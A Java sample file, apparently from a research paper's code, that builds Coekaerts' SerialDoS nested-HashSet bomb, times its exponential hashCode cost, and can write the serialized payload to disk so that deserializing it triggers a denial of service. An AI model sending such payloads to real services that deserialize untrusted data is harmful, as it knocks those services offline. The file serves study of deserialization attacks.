package io.github.ssc_fort.ttt.samples;

import java.io.ByteArrayOutputStream;
import java.io.FileOutputStream;
import java.io.ObjectOutputStream;
import java.util.HashSet;
import java.util.Set;

/**
 * The motivating example of the paper (Listing 1.1): Wouter Coekaerts' <b>SerialDoS</b>.
 *
 * <p>It builds a many-to-many graph of nested {@link HashSet}s in which every child is
 * referenced by two parents. {@code HashSet.hashCode()} is recursive over its elements, so
 * evaluating the root's hash code does work exponential in the nesting depth — a tiny input
 * that causes disproportionate CPU use. This is the pure-Java baseline for the three T's:
 *
 * <ul>
 *   <li><b>Topology</b> — the many-to-many HashSet graph;</li>
 *   <li><b>Traversal</b> — the recursive {@code HashSet.hashCode()};</li>
 *   <li><b>Trigger</b>  — {@code readObject} during Java deserialisation (or an explicit
 *       {@code hashCode()} call) activates the traversal.</li>
 * </ul>
 *
 * Depends only on the JDK, so it runs anywhere with no external libraries.
 */
public final class SerialDos {

    private SerialDos() {}

    /** Builds the nested-HashSet bomb of the given depth. Returns the root set. */
    public static Set<Object> build(int depth) {
        Set<Object> root = new HashSet<>();
        Set<Object> s1 = root;
        Set<Object> s2 = new HashSet<>();
        for (int i = 0; i < depth; i++) {
            Set<Object> child1 = new HashSet<>();
            Set<Object> child2 = new HashSet<>();
            child1.add("foo");
            s1.add(child1);
            s1.add(child2);
            s2.add(child1);
            s2.add(child2);
            s1 = child1;
            s2 = child2;
        }
        return root;
    }

    /** Serialises a depth-{@code depth} bomb to {@code path}; deserialising it triggers the DoS. */
    public static void writePayload(String path, int depth) throws Exception {
        try (ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream(path))) {
            oos.writeObject(build(depth));
        }
    }

    /** Serialised size in bytes of a depth-{@code depth} bomb (illustrates how small it is). */
    public static int payloadSize(int depth) throws Exception {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        try (ObjectOutputStream oos = new ObjectOutputStream(bos)) {
            oos.writeObject(build(depth));
        }
        return bos.size();
    }

    /**
     * Demo: measure how the cost of the recursive traversal (hashCode) grows with depth.
     * Kept to small depths so the demo itself terminates quickly.
     */
    public static void main(String[] args) throws Exception {
        int maxDepth = args.length > 0 ? Integer.parseInt(args[0]) : 22;
        System.out.println("depth  payloadBytes  hashCodeMillis");
        for (int d = 2; d <= maxDepth; d++) {
            Set<Object> bomb = build(d);
            int bytes = payloadSize(d);
            long t0 = System.nanoTime();
            bomb.hashCode();                       // the recursive traversal
            long ms = (System.nanoTime() - t0) / 1_000_000;
            System.out.printf("%4d  %11d  %14d%n", d, bytes, ms);
        }
        if (args.length > 1) {
            writePayload(args[1], maxDepth);
            System.out.println("wrote serialized payload to " + args[1]);
        }
    }
}
